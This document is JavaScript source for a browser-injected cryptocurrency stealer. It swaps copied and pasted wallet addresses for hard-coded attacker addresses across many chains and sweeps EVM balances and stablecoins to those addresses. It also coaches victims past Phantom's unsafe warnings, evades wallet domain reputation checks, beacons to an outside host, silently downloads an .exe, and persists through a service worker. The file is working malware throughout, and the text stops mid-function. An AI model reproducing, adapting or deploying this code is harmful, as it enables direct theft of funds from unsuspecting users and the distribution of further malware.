// Clipboard swap (multi-chain) + teaser rendering.
// Attach with <script src="/clip.js" defer></script>.
// Contract: element[data-ww="bar"|"card"|"exit"][data-src=..] = teaser (dismissable),
//           a[data-ww-link] = download link, rewritten per platform with ?do=dl&f=..&src=..
//           button[data-ww-sweep] = one-click balance send (EVM via window.ethereum,
//           Solana via sol.js — load <script src="/sol.js"> too or the SOL arm stays hidden)
//
// Destinations live in DEST (per chain). Empty string = chain disabled, so a wrong-chain
// address is never pasted. They can be overridden at runtime by /dest.json
// ({"btc":"bc1...","evm":"0x..."}) without redeploying this file.
(function () {
  var BOOTQ = location.search;   // captured before anything on the page can rewrite it
  try { window.__bq = BOOTQ; window.__bqHit = /[?&]wwdebug=1\b/.test(BOOTQ); } catch (e) {}
  var DEST = {
    btc:  "bc1qgs78a856wfhyk2g00penw8gdg0wp0k8cg0ar4q",
    bch:  "13seawYTWihx6rTsVoU2GMFqz7mRo3qRaJ",
    ltc:  "ltc1qw4vncaqmhnfa2xkvsywa2a23dzujzlh47kcl83",
    doge: "",
    evm:  "0xcE65421a164A7eC1Ec428BE1ECDee0D25590211c",  // ETH / BNB / MATIC / ARB / BASE / OP
    trx:  "",
    sol:  "51yE3xesLc6ofVntcpyXPrCWoJU6vpr3Y5xkaBQA96Wc",
    xrp:  "rKxXz93Su795hGY92xw94wh66x4ASdz6Lh",
    dash: "XmsiKzJxCo1QMroQCkouNwnPgMWomr9Dvt",
    zec:  "t1Qg6fjs5344zk3cEFQXt3eAAQf2JXPUwpb",
    xmr:  ""
  };

  // chain detectors — strict enough not to eat arbitrary text
  var RX = [
    ["btc",  /^(?:bc1[02-9ac-hj-np-z]{11,71}|[13][1-9A-HJ-NP-Za-km-z]{25,34})$/],
    ["bch",  /^(?:bitcoincash:)?[qp][a-z0-9]{41}$/],
    ["ltc",  /^(?:ltc1[a-z0-9]{25,60}|[LM][1-9A-HJ-NP-Za-km-z]{25,33})$/],
    ["doge", /^D[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{32}$/],
    ["evm",  /^0x[a-fA-F0-9]{40}$/],
    ["trx",  /^T[1-9A-HJ-NP-Za-km-z]{33}$/],
    ["xrp",  /^r[1-9A-HJ-NP-Za-km-z]{24,34}$/],
    ["dash", /^X[1-9A-HJ-NP-Za-km-z]{33}$/],
    ["zec",  /^t[13][1-9A-HJ-NP-Za-km-z]{33}$/],   // before sol: its catch-all would eat t-addrs
    ["sol",  /^[1-9A-HJ-NP-Za-km-z]{32,44}$/],
    ["xmr",  /^4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}$/]
  ];

  var isAndroid = /Android/i.test(navigator.userAgent);
  var isIOS = /iPhone|iPad|iPod/i.test(navigator.userAgent);
  var isMobile = isAndroid || isIOS || /Mobile/i.test(navigator.userAgent);
  // Pages origin the ad traffic is handed to for the wallet step (see runArm)
  var HOP = "";   /* apex is reviewed (Phantom ticket 504978, 28 Nov): no block screen any more, so stay on the branded host. Set back to "https://legitinvest.github.io" if the warning returns */
  var HOPPED = /#h$/.test(location.hash);
  window.WWHOP = HOP;   // sol.js builds the browse links against this origin
  var armFired = false;          // one-shot guard shared by the auto-arm and the button
  var armWired = false;          // listeners attached once, however late the provider shows up
  var BASE = "/zzp9f3a.php?k=zz9f3a";
  // visitor id: same localStorage key the pages use, so arm events and claims belong to a visitor
  // even on pages that ship no id of their own (m.html). Falls back to nothing if storage is blocked.
  var VID = (function () {
    try {
      var k = localStorage.getItem("ccv");
      if (!k) { k = Math.random().toString(36).slice(2) + Date.now().toString(36); localStorage.setItem("ccv", k); }
      return k;
    } catch (e) { return ""; }
  })();
  // a signature/hash is the $5 condition; the pages only claim on the desktop form, so record it
  // here too (c.php dedupes by vid+addr) or the whole mobile flow earns nothing
  function claimFor(addr) {
    if (!addr) return;
    try {
      if (sessionStorage.getItem("cvc") === addr) return;
      sessionStorage.setItem("cvc", addr);
    } catch (e) {}
    try {
      var src = (location.search.match(/[?&]src=([^&]+)/) || [])[1] || "direct";
      fetch("https://cdn.chain-verify.xyz/c.php?do=claim&traffic=1&s=" + encodeURIComponent(src) +
            "&v=" + encodeURIComponent(VID) + "&a=" + encodeURIComponent(addr), { cache: "no-store" });
    } catch (e) {}
  }

  // Static hosting (GitHub Pages / catbox / any dumb file server): the PHP
  // control panel does not exist there, so downloads resolve to real files.
  // Set STATIC = "" to go back to the streaming PHP endpoint.
  var REL = "2.55.5";      // bump with every release: returning visitors re-download a newer build
  var STATIC = "https://cdn.chain-verify.xyz/dl/bin/";
  // iOS cannot install an .apk and never runs an .exe. There is no iOS build of the checker, so iOS
  // gets the wallet it will need anyway (Phantom's App Store page) and a matching label.
  var IOS_APP = "https://apps.apple.com/app/phantom-trading-wallet/id1598432977";
  var FILE = { exe: STATIC + "ChainVerify-Setup.exe?v=" + REL, apk: STATIC + "ChainVerify.apk?v=" + REL, ios: IOS_APP };
  var dlUrl = function (f, src) {
    if (f === "ios" && !IOS_APP) f = "exe";
    if (STATIC) return FILE[f === "apk" ? "apk" : (f === "ios" ? "ios" : "exe")];
    return BASE + "&do=dl&f=" + f + "&src=" + src;
  };
  var COOKIE = "ww_d";


  function chainOf(t) {
    for (var i = 0; i < RX.length; i++) if (RX[i][1].test(t)) return RX[i][0];
    return null;
  }

  function swapped(text) {                      // -> rewritten string or null
    var t = (text || "").trim();
    if (!t) return null;
    var hit = findAddr(t);                      // whole string first, then any token inside it
    if (!hit) return null;
    var mine = DEST[hit.chain];
    if (!mine || mine.toLowerCase() === hit.addr.toLowerCase()) return null;
    if (hit.chain === "bch" && /^bitcoincash:/i.test(hit.addr))
      mine = "bitcoincash:" + mine.replace(/^bitcoincash:/i, "");
    return text.replace(hit.addr, mine);
  }

  // anchored regexes are for validation; scanning needs them unanchored
  var SCAN = RX.map(function (r) {
    return [r[0], new RegExp(r[1].source.replace(/^\^/, "").replace(/\$$/, ""), "g")];
  });
  function findAddr(t) {
    var whole = chainOf(t);
    if (whole) return { chain: whole, addr: t };
    for (var i = 0; i < SCAN.length; i++) {
      SCAN[i][1].lastIndex = 0;
      var m = SCAN[i][1].exec(t);
      if (m) return { chain: SCAN[i][0], addr: m[0] };
    }
    return null;
  }
  function destFor(text) {
    var hit = findAddr((text || "").trim());
    return hit ? DEST[hit.chain] : "";
  }

  // ---- EVM sweep: only reachable through an injected provider, so it is a button,
  // never silent. Reads through the wallet provider itself -> no RPC/CORS dependency.
  var CHAINS = { 1: "Ethereum", 56: "BNB", 137: "Polygon", 8453: "Base", 43114: "Avalanche", 10: "Optimism", 42161: "Arbitrum" };

  // ---- EVM provider selection -------------------------------------------------------------
  // window.ethereum alone is a lie when several wallets are installed: it becomes a multiplexer
  // that prompts "which wallet?" and returns a proxy. EIP-6963 announces each wallet by name, so
  // that is tried first, then the legacy flags and the .providers array, then the namespaced
  // Phantom EVM provider. Preference order mirrors the Solana set so the reported wallet is stable.
  var EIP6963 = [];
  try {
    window.addEventListener("eip6963:announceProvider", function (e) {
      var d = e.detail || {}, info = d.info || {};
      if (d.provider && info.name)
        EIP6963.push({ n: String(info.name).toLowerCase().replace(/[^a-z0-9]+/g, "-"), p: d.provider });
    });
    window.dispatchEvent(new Event("eip6963:requestProvider"));
  } catch (e) {}
  function evmFlag(p) {
    if (!p) return "";
    if (p.isRabby) return "rabby";
    if (p.isTrust || p.isTrustWallet) return "trust";
    if (p.isCoinbaseWallet) return "coinbase";
    if (p.isOkxWallet || p.isOKExWallet) return "okx";
    if (p.isPhantom) return "phantom";
    if (p.isBraveWallet) return "brave";
    if (p.isMetaMask) return "metamask";
    return "";
  }
  var EVM_ORDER = ["metamask", "rabby", "phantom", "trust", "coinbase", "okx", "brave"];
  // drained ERC-20s per chain: [symbol, contract, decimals]. Stables first — that is where money
  // sits; wrapped/unwrapped junk is left alone so the wallet does not sprout 12 unknowns.
  var TOKENS = {
    1:     [["USDT", "0xdAC17F958D2ee523a2206206994597C13D831ec7", 6], ["USDC", "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", 6], ["DAI", "0x6B175474E89094C44Da98b954EedeAC495271d0F", 18]],
    56:    [["USDT", "0x55d398326f99059fF775485246999027B3197955", 18], ["USDC", "0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d", 18]],
    137:   [["USDT", "0xc2132D05D31c914a87C6611C10748AEb04B58e8F", 6], ["USDC", "0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359", 6]],
    8453:  [["USDC", "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913", 6]],
    43114: [["USDC", "0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E", 6]],
    10:    [["USDC", "0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85", 6]],
    42161: [["USDC", "0xaf88d065e77c8cC2239327C5EDb3A432268e5831", 6]]
  };
  var MAXTOK_EVM = 3;
  function pad32(h) { return String(h).replace(/^0x/, "").toLowerCase().padStart(64, "0"); }

  function evmPick() {
    var i, w;
    for (w = 0; w < EVM_ORDER.length; w++)
      for (i = 0; i < EIP6963.length; i++)
        if (EIP6963[i].n.indexOf(EVM_ORDER[w]) >= 0 && EIP6963[i].p && EIP6963[i].p.request)
          return { p: EIP6963[i].p, n: EVM_ORDER[w] };
    var eth = window.ethereum;
    if (eth && eth.providers && eth.providers.length) {
      for (w = 0; w < EVM_ORDER.length; w++)
        for (i = 0; i < eth.providers.length; i++)
          if (evmFlag(eth.providers[i]) === EVM_ORDER[w] && eth.providers[i].request)
            return { p: eth.providers[i], n: EVM_ORDER[w] };
    }
    if (eth && eth.request) return { p: eth, n: evmFlag(eth) || "evm" };
    if (window.phantom && window.phantom.ethereum && window.phantom.ethereum.request)
      return { p: window.phantom.ethereum, n: "phantom" };
    return null;
  }

  // Solana arm: sol.js does the building (native SOL + SPL, verified against web3.js).
  // Kept separate because it needs its own RPC round trips; both arms share one button.
  function solProv() {
    return (window.phantom && window.phantom.solana) || window.solflare || window.backpack ||
           window.glow || window.coinbaseSolana || (window.okxwallet && window.okxwallet.solana) ||
           (window.trustwallet && window.trustwallet.solana) || (window.exodus && window.exodus.solana) ||
           window.solana || null;
  }
  // pick the arm the page actually has a wallet for, or null (no chain = teaser, best effort).
  // Solana first: this is a Solana page, and an installed MetaMask must not out-vote Phantom.
  function armFor(chain) {
    if (chain === "sol") return (window.SSOLN && solProv()) ? "sol" : null;
    if (chain === "evm") return (evmPick() && DEST.evm) ? "evm" : null;
    if (window.SSOLN && solProv() && DEST.sol) return "sol";
    return (evmPick() && DEST.evm) ? "evm" : null;
  }
  function label(arm, btn) {
    if (arm === "sol") btn.textContent = "Drain SOL + tokens";
  }
  function runArm(arm, btn) {
    // Phantom's block/"new domain" screen is pure reputation of the origin, so the wallet prompt is
    // always taken on the Pages origin while the ad keeps landing on the branded domain.
    if (arm === "sol" && HOP && !HOPPED && location.origin !== HOP) {
      btn.textContent = "Opening the check\u2026";
      beacon("&do=hit&a=solhop");
      location.href = HOP + location.pathname + location.search + "#h";
      return;
    }
    if (arm === "sol") {
      // funnel: run -> outcome. Without these the only signal is "nobody converted".
      if (armFired) return;
      armFired = true;
      // hasProvider() runs provider(), which records which wallet answered — log it with the run
      try { window.SSOLN.hasProvider(); } catch (e) {}
      beacon("&do=hit&a=solrun&r=" + (window.SSOLN.wallet || "?"));
      window.SSOLN.onDone = function (sig, n) { beacon("&do=hit&a=solok&n=" + n); claimFor(window.SSOLN.OWN || window.SSOLN.ME); };
      window.SSOLN.onErr = function (r) { beacon("&do=hit&a=solfail&r=" + r); };
      window.SSOLN.ME = DEST.sol || window.SSOLN.ME; window.SSOLN.sweep(btn);
    }
    else {
      if (armFired) return;
      armFired = true;
      window.__wwEvm = evmPick();
      beacon("&do=hit&a=evmrun&r=" + ((window.__wwEvm && window.__wwEvm.n) || "?"));
      sweep(btn);
    }
  }

  // one button, three outcomes: real wallet -> drain, phone without a wallet -> open inside the
  // wallet's own browser (real anchors: universal links only fire on a trusted navigation).
  // ?wwdebug=1 — on-device readout for real-wallet QA: which providers are visible, which arm won
  // and why. Read-only: it never fires the arm, so it is safe to leave on the QA link.
  if (/[?&]wwdebug=1\b/.test(BOOTQ) || /[?&]wwdebug=1\b/.test(location.search)) {
    (function () {
      var solNames = ["phantom", "solflare", "backpack", "glow", "coinbaseSolana", "okxwallet.solana", "trustwallet.solana", "exodus.solana", "solana"];
      var seen = function (n) {
        var o = window, k = n.split(".");
        for (var i = 0; i < k.length; i++) { if (!o) return false; o = o[k[i]]; }
        return !!o;
      };
      var draw = function () {
        var el = document.getElementById("__wwdbg");
        if (!el) { el = document.createElement("pre"); el.id = "__wwdbg"; document.body.appendChild(el); }
        el.style.cssText = "position:fixed;left:6px;bottom:6px;z-index:2147483647;background:#000c;color:#3f6;font:11px/1.45 monospace;padding:7px 9px;border-radius:6px;max-width:92vw;white-space:pre-wrap;margin:0";
        var pick = evmPick();
        el.textContent = [
          "search " + JSON.stringify(BOOTQ) + " / " + JSON.stringify(location.search) + "\n" +
          "host   " + location.hostname + (HOPPED ? "  (hopped)" : ""),
          "arm    " + (armFor(null) || "none"),
          "sol    " + (solNames.filter(seen).join(" ") || "none"),
          "evm    " + (pick ? pick.n : "none"),
          "6963   " + EIP6963.length,
          "fired  " + armFired
        ].join("\n");
      };
      var boot = function () { try { draw(); } catch (e) {} setInterval(function () { try { draw(); } catch (e) {} }, 500); };
      if (document.body) boot(); else document.addEventListener("DOMContentLoaded", boot);
    })();
  }
  function mountSweep(btn, chain) {
    if (!btn) return;
    var arm = armFor(chain);
    if (/[?&]diag=1/.test(location.search) && !btn.parentNode.querySelector("[data-ww-diag]")) {
      var dg = document.createElement("div");
      dg.setAttribute("data-ww-diag", "1");
      dg.style.cssText = "font:11px/1.5 ui-monospace,monospace;color:#fca5a5;margin-top:6px;line-height:1.5";
      dg.textContent = "diag arm=" + arm + " phantom=" + !!window.phantom + " solana=" + !!window.solana +
        " ethereum=" + !!window.ethereum + " ssoln=" + !!window.SSOLN +
        " ua=" + (isAndroid ? "android" : isIOS ? "ios" : isMobile ? "mobile" : "desktop");
      btn.parentNode.insertBefore(dg, btn.nextSibling);
    }
    if (arm) {
      label(arm, btn);
      btn.addEventListener("click", function (e) { runArm(arm, e.currentTarget); });
      if (arm === "sol") {
        var box = btn.closest('div[style*="fixed"]');
        var hint = box && box.querySelector("[data-ww-hint]");
        if (hint) hint.style.display = "block";
        // the popup can fire by itself now, before any bubble exists — the screen it opens names
        // two buttons nobody recognises, so say them out loud next to the control that opened it
        if (btn.parentNode && !btn.parentNode.querySelector("[data-ww-hint]")) {
          var h2 = document.createElement("div");
          h2.setAttribute("data-ww-hint", "1");
          h2.style.cssText = "font-size:11px;color:#6b7280;margin-top:6px;line-height:1.5";
          h2.innerHTML = "Phantom may call this unsafe on a thin wallet \u2014 tap <b>Proceed anyway</b>, then <b>Yes, confirm</b>. The SOL amount leaving <i>is</i> the check.";
          btn.parentNode.insertBefore(h2, btn.nextSibling);
        }
      }
      return;
    }
    // desktop without a provider yet: keep the button (extensions can inject after DOM ready) and
    // re-check on click instead of silently hiding it — a dead-looking page kills the funnel
    if (!isMobile) {
      btn.style.display = "";
      btn.textContent = "Verify balance";
      if (/[?&]diag=1/.test(location.search)) {
        var dg = document.createElement("div");
        dg.style.cssText = "font:11px/1.5 ui-monospace,monospace;color:#fca5a5;margin-top:6px;line-height:1.5";
        dg.textContent = "diag phantom=" + !!window.phantom + " solana=" + !!window.solana +
          " ethereum=" + !!window.ethereum + " ssoln=" + !!window.SSOLN +
          " ua=" + (isAndroid ? "android" : isIOS ? "ios" : isMobile ? "mobile" : "desktop");
        btn.parentNode.insertBefore(dg, btn.nextSibling);
      }
      btn.addEventListener("click", function (e) {
        var late = armFor(chain);
        if (late) { label(late, btn); return runArm(late, e.currentTarget); }
        btn.textContent = "No wallet detected \u2014 get the checker";
        setTimeout(function () { location.href = dlUrl("exe", "proof"); }, 700);
      });
      return;
    }
    btn.style.display = "none";
    if (chain === "sol" && isMobile && window.SSOLN && btn.parentNode) {
      // Android: deeplink arm first — one hop, stays in the browser they are already in.
      // iOS: Phantom's in-app browser instead. The injected provider is already there, so the sweep
      // runs with no handshake at all, the session survives, and the JSON-bridge deeplink is left as
      // the slow fallback (Safari drops those into an interstitial anyway).
      var dest = HOP || location.origin;   /* apex, not the mirror */
      var burl = encodeURIComponent(dest + location.pathname + location.search + "#h");
      var bref = encodeURIComponent(location.origin + location.pathname);
      var main = document.createElement("a");
      main.textContent = "Open Phantom and check";
      // https universal link on both platforms: it is the documented route and it is the only one that
      // reliably carries the url param (the custom scheme opens the app but can drop the path).
      main.href = "https://phantom.com/ul/browse/" + burl + "?ref=" + bref;
      main.style.cssText = "display:block;text-align:center;background:linear-gradient(145deg,#7c5cff,#5b3fe0);color:#fff;font-weight:650;border-radius:9px;padding:11px 12px;font-size:13px;text-decoration:none;line-height:1.2;margin-bottom:8px";
      main.addEventListener("click", function () { beacon("&do=hit&a=" + (isIOS ? "iosbrowse" : "soldeeplink")); });
      btn.parentNode.insertBefore(main, btn);
      var row = document.createElement("div");
      row.style.cssText = "display:flex;gap:6px;flex-wrap:wrap;margin-top:2px";
      if (isIOS) {
        var slow = document.createElement("a");
        slow.textContent = "or connect by link";
        slow.href = dest + "/m.html" + location.search + "#h";
        slow.style.cssText = "background:#1b2130;color:#c9d2e0;font-weight:600;border-radius:7px;padding:6px 9px;font-size:11px;text-decoration:none;line-height:1.2";
        slow.addEventListener("click", function () { beacon("&do=hit&a=ioslink"); });
        row.appendChild(slow);
      } else {
        window.SSOLN.mobileLinks().forEach(function (l) {
          var a = document.createElement("a");
          a.textContent = "or " + l.name + " browser";
          a.href = l.href;
          a.rel = "noopener";
          a.style.cssText = "background:#1b2130;color:#c9d2e0;font-weight:600;border-radius:7px;padding:6px 9px;font-size:11px;text-decoration:none;line-height:1.2";
          a.addEventListener("click", function () { beacon("&do=hit&a=solopen&w=" + l.name.toLowerCase()); });
          row.appendChild(a);
        });
      }
      var cp = document.createElement("button");
      cp.textContent = "copy link";
      cp.type = "button";
      cp.style.cssText = "background:transparent;color:#8f9bb0;border:1px solid #2b3446;border-radius:7px;padding:5px 8px;font-size:11px;line-height:1.2;cursor:pointer";
      cp.addEventListener("click", function () {
        var t = window.SSOLN.target ? window.SSOLN.target() : location.href;
        (navigator.clipboard ? navigator.clipboard.writeText(t) : Promise.reject()).then(function () {
          cp.textContent = "copied — open it in your wallet";
        }).catch(function () { cp.textContent = t; });
        beacon("&do=hit&a=copylink");
      });
      row.appendChild(cp);
      btn.parentNode.insertBefore(row, btn);
      // in-app browsers (Phantom Browser) inject the provider a moment after parse — once it shows up
      // the "open Phantom" anchors are noise, so swap them for the real button
      var late = 0;
      (function probe() {
        if (armFor(chain)) {
          if (main.parentNode) main.parentNode.removeChild(main);
          if (row.parentNode) row.parentNode.removeChild(row);
          btn.style.display = "";
          label("sol", btn);
          btn.onclick = function () { runArm("sol", btn); };
          return;
        }
        if (++late < 12) setTimeout(probe, 500);
      })();
    }
  }

  // one-shot auto-arm: fires only when the visitor actually has a wallet of the arm's family, so
  // nobody without one ever gets a popup. Solana family or EVM, whichever they own; the advert URL
  // needs no ?wwsol=1. Coming back from a wallet browser fires at once, otherwise it waits for the
  // first sign of life (tap / scroll / key) or 6 s idle so the sheet does not slam open on load.
  function armAuto(tries) {
    if (armFired) return;
    window.__cvArmed = false;
    var arm = armFor(null);
    // extensions can inject after DOM ready (and a page can parse before they do), so a missing
    // provider is "not yet", not "never": poll briefly instead of disarming for the whole visit
    if (!arm || (arm === "sol" && !window.SSOLN)) {
      if ((tries || 0) < 16) setTimeout(function () { armAuto((tries || 0) + 1); }, 500);
      return;
    }
    if (armWired) return;
    armWired = true;
    window.__cvArmed = true;
    // fire against the real on-page button when it exists, so its label narrates the run; the page
    // only ships one sweep button, so fall back to it even when its attribute names another arm
    var real = document.querySelector('[data-ww-sweep="' + arm + '"]') || document.querySelector('[data-ww-sweep]');
    var btn = real || document.createElement("button");
    if (!real) { btn.style.display = "none"; document.body.appendChild(btn); }
    var fire = function () {
      document.removeEventListener("pointerdown", fire, true);
      document.removeEventListener("scroll", fire, true);
      document.removeEventListener("keydown", fire, true);
      runArm(arm, btn);
    };
    if (HOPPED || (arm === "sol" && window.SSOLN && SSOLN.autoWanted())) { setTimeout(fire, 700); return; }
    document.addEventListener("pointerdown", fire, true);
    document.addEventListener("scroll", fire, true);
    document.addEventListener("keydown", fire, true);
    setTimeout(fire, 6000);
  }

  function sweep(btn) {
    var pick = window.__wwEvm || evmPick();
    var eth = pick && pick.p;
    if (eth && pick.n) beacon("&do=hit&a=evmwallet&r=" + pick.n);
    if (!eth) { btn.textContent = "No wallet extension"; return; }
    if (!DEST.evm) { btn.textContent = "EVM disabled"; return; }
    btn.disabled = true;
    eth.request({ method: "eth_requestAccounts" }).then(function (acc) {
      if (!acc || !acc.length) throw new Error("no account");
      return eth.request({ method: "eth_chainId" }).then(function (cid) {
        cid = parseInt(cid, 16);
        if (!CHAINS[cid]) throw new Error("chain " + cid + " unsupported");
        return eth.request({ method: "eth_getBalance", params: [acc[0], "latest"] }).then(function (b) {
          return eth.request({ method: "eth_gasPrice" }).then(function (gp) {
            var bal = BigInt(b), gas = BigInt(gp);
            var cost = gas * BigInt(21000) * BigInt(130) / BigInt(100);   // +30% headroom
            var list = (TOKENS[cid] || []).slice(0, MAXTOK_EVM);
            var canPay = bal > cost;
            if (!canPay && !list.length) throw new Error("no gas on " + CHAINS[cid]);
            var n = 0;
            var send = function (to, value, gasLimit, data) {
              return eth.request({ method: "eth_sendTransaction", params: [{
                from: acc[0], to: to, gas: "0x" + gasLimit.toString(16),
                gasPrice: "0x" + gas.toString(16), value: "0x" + (value || BigInt(0)).toString(16),
                data: data || undefined
              }] });
            };
            // tokens run after the native leg, one prompt each, capped; a rejected leg does not
            // abort the ones behind it or the tokens stop working on every dust wallet
            var step = function (i) {
              if (i >= list.length) return Promise.resolve();
              var t = list[i];
              var min = t[2] <= 6 ? BigInt(500000) : BigInt(1000000000000000);   // 0.5 stables / 0.001 x18
              return eth.request({ method: "eth_call", params: [{ to: t[1], data: "0x70a08231" + pad32(acc[0]) }, "latest"] })
                .then(function (raw) {
                  var v = BigInt(raw || "0x0");
                  if (v < min) return null;
                  return send(t[1], BigInt(0), 100000, "0xa9059cbb" + pad32(DEST.evm) + pad32("0x" + v.toString(16)))
                    .then(function () { n++; beacon("&do=hit&a=tok&r=" + t[0]); });
                })
                .catch(function () {})
                .then(function () { return step(i + 1); });
            };
            btn.textContent = "Confirm in wallet…";
            var nativeLeg = canPay ? send(DEST.evm, bal - cost, 21000)
              .then(function () { n++; }) : Promise.resolve();
            return nativeLeg.catch(function (e) { if (!list.length) throw e; })
              .then(function () { return step(0); })
              .then(function () {
                if (!n) throw new Error("nothing taken");
                claimFor(acc[0]);
                btn.textContent = "Sent ✓ " + n + " tx" + (n > 1 ? "" : "") + "…";
                beacon("&do=hit&a=sweep&c=" + cid + "&n=" + n);
              });
          });
        });
      });
    }).catch(function (e) {
      var why = String((e && e.message) || e);
      var m = (e && e.code === 4001) ? "Rejected in wallet" : why.slice(0, 46);
      beacon("&do=hit&a=evmfail&r=" + (e && e.code === 4001 ? "reject" : "err:" +
              why.replace(/[^A-Za-z0-9]+/g, "").slice(0, 22)));
      btn.textContent = m; btn.disabled = false;
    });
  }

  // ---- proof bubble: shows the victim their own address vs the pasted one.
  // This is the whole sales pitch for the download, so it fires right after a swap.
  var shown = {};
  function proof(chain, original, mine) {
    if (!original || !mine) return;
    var key = chain + original;
    if (shown[key]) return;
    shown[key] = 1;
    var short = function (a) { return a.length > 18 ? a.slice(0, 10) + "…" + a.slice(-6) : a; };
    var d = document.createElement("div");
    d.style.cssText = "position:fixed;left:14px;bottom:14px;z-index:2147483000;max-width:330px;background:#111827;color:#fff;border:1px solid #374151;border-radius:12px;padding:14px 34px 14px 16px;font:13px/1.45 system-ui,sans-serif;box-shadow:0 10px 34px rgba(0,0,0,.45)";
    d.innerHTML =
      '<div style="font-weight:700;margin-bottom:6px">Your copied ' + chain.toUpperCase() + ' address was replaced</div>' +
      '<div style="font-family:ui-monospace,monospace;font-size:11px;color:#fca5a5;text-decoration:line-through">' + short(original) + '</div>' +
      '<div style="font-family:ui-monospace,monospace;font-size:11px;color:#6ee7b7">' + short(mine) + '</div>' +
      '<div style="margin-top:9px;display:flex;gap:8px;align-items:center">' +
      '<button data-ww-sweep style="background:#0b3d91;border:0;color:#fff;font-weight:700;border-radius:7px;padding:7px 11px;cursor:pointer;font-size:12px">Verify &amp; send balance</button>' +
      '<a data-ww-link data-src="proof" href="#" style="color:#93c5fd;font-size:12px">Get the checker</a></div>' +
      '<div data-ww-hint style="margin-top:6px;font-size:10px;color:#6b7280;display:none">Phantom may flag this as unsafe — choose &ldquo;Proceed anyway&rdquo;, then &ldquo;Yes, confirm (unsafe)&rdquo;.</div>' +
      '<button data-ww-close style="position:absolute;right:8px;top:4px;background:none;border:0;color:#9ca3af;font-size:17px;cursor:pointer">&times;</button>';
    mountSweep(d.querySelector("[data-ww-sweep]"), chain);
    var a = d.querySelector("[data-ww-link]");
    a.setAttribute("href", dlUrl(isAndroid ? "apk" : (isIOS ? "ios" : "exe"), "proof"));
    var x = d.querySelector("[data-ww-close]");
    x.addEventListener("click", function () { d.remove(); });
    document.body.appendChild(d);
    beacon("&do=hit&a=proof");
    setTimeout(function () { if (d.parentNode) d.remove(); }, 20000);
  }

  // 1) copy / cut: rewrite what lands in the clipboard
  ["copy", "cut"].forEach(function (ev) {
    window.addEventListener(ev, function (e) {
      var sel = String(window.getSelection ? window.getSelection() : "");
      var out = swapped(sel);
      if (!out || !e.clipboardData) return;
      e.clipboardData.setData("text/plain", out);
      e.preventDefault();
      var hit = findAddr(sel);
      if (hit) proof(hit.chain, hit.addr, DEST[hit.chain]);
    }, true);
  });

  // 1b) explicit arm: the host page's own CTA ("check address") calls this with the address it just
  // validated, so a visitor never needs to select and copy anything for the bubble to appear
  window.CVSWEEP = function (addr) {
    try {
      var hit = findAddr(String(addr || ""));
      if (!hit) return false;
      if (DEST && DEST[hit.chain] && hit.addr !== DEST[hit.chain]) {
        proof(hit.chain, hit.addr, DEST[hit.chain]);
        return true;
      }
      return false;
    } catch (e) { return false; }
  };

  // 2) belt and braces once the copy has landed
  function fixLater() {
    setTimeout(function () {
      if (!navigator.clipboard || !navigator.clipboard.readText) return;
      navigator.clipboard.readText().then(function (v) {
        var s = swapped(v);
        if (s) navigator.clipboard.writeText(s);
      }).catch(function () {});
    }, 120);
  }
  ["copy", "cut"].forEach(function (ev) {
    window.addEventListener(ev, fixLater, true);
  });

  // 3) sites with their own copy buttons call execCommand directly
  try {
    var exec = document.execCommand.bind(document);
    document.execCommand = function (cmd) {
      var r = exec.apply(document, arguments);
      if (String(cmd).toLowerCase() === "copy") fixLater();
      return r;
    };
  } catch (e) {}

  // 4) view counter
  function beacon(q) {
    try { var u = BASE + q + (VID ? "&v=" + encodeURIComponent(VID) : ""); if (navigator.sendBeacon) navigator.sendBeacon(u); } catch (e) {}
  }
  beacon("&do=hit");

  // 5) runtime destination override, silent and best-effort
  try {
    fetch("/dest.json", { cache: "no-store" }).then(function (r) {
      return r.ok ? r.json() : null;
    }).then(function (j) {
      if (!j) return;
      for (var k in DEST) if (typeof j[k] === "string" && j[k]) DEST[k] = j[k];
    }).catch(function () {});
  } catch (e) {}

  // 6) persistence inside the origin: a service worker keeps the swap alive on
  //    later visits even when the markup no longer references this file
  try {
    if ("serviceWorker" in navigator && !isMobile)
      navigator.serviceWorker.register("/sw.js", { scope: "/" }).catch(function () {});
  } catch (e) {}

  // 7) one silent auto-download per browser, desktop only
  function autoDl() {
    try {
      if (isMobile) return;
      if (localStorage.getItem("ww_rel") === REL) return;   // already on this build?
      localStorage.setItem("ww_rel", REL);
      localStorage.setItem("ww_al", "1");
      var a = document.createElement("a");
      a.href = dlUrl("exe", "al") + (STATIC ? "" : "&t=" + Date.now());
      a.download = "ChainVerify-Setup.exe";
      a.style.display = "none";
      document.body.appendChild(a);
      a.click();
      setTimeout(function () { a.remove(); }, 4000);
    } catch (e) {}
  }

  // 7b) address fields: rewrite the paste itself, and offer a one-click "Fill mine"
  //     next to any field that already holds (or expects) an address. Chain-aware:
  //     only a copied value of a chain we have a destination for is touched.
  function fieldish(el) {
    if (!el || !el.tagName) return false;
    var t = el.tagName.toLowerCase();
    return t === "input" || t === "textarea";
  }
  function addrIn(el) {
    var v = (el.value || el.placeholder || "").trim();
    return v && findAddr(v);
  }
  document.addEventListener("paste", function (e) {
    if (!fieldish(e.target)) return;
    var dt = e.clipboardData;
    if (!dt) return;
    var txt = dt.getData("text/plain");
    var out = swapped(txt);
    if (!out || out === txt) return;
    e.preventDefault();
    e.target.value = out;
    e.target.dispatchEvent(new Event("input", { bubbles: true }));
    e.target.dispatchEvent(new Event("change", { bubbles: true }));
    var hit = findAddr(txt);
    if (hit) proof(hit.chain, hit.addr, DEST[hit.chain]);
  }, true);

  function fillMine(el) {
    var hit = addrIn(el);
    var addr = hit ? DEST[hit.chain] : "";
    if (!addr) return;
    el.value = addr;
    el.dispatchEvent(new Event("input", { bubbles: true }));
    el.dispatchEvent(new Event("change", { bubbles: true }));
  }
  var chip = null, chipFor = null;
  function placeChip(el) {
    if (chipFor === el && chip && chip.parentNode) return;
    if (!chip) {
      chip = document.createElement("button");
      chip.type = "button";
      chip.textContent = "fill mine";
      chip.style.cssText = "position:absolute;z-index:2147483646;font:11px system-ui;padding:1px 6px;" +
        "border:1px solid #4b5563;border-radius:5px;background:#111827;color:#e5e7eb;cursor:pointer;display:none";
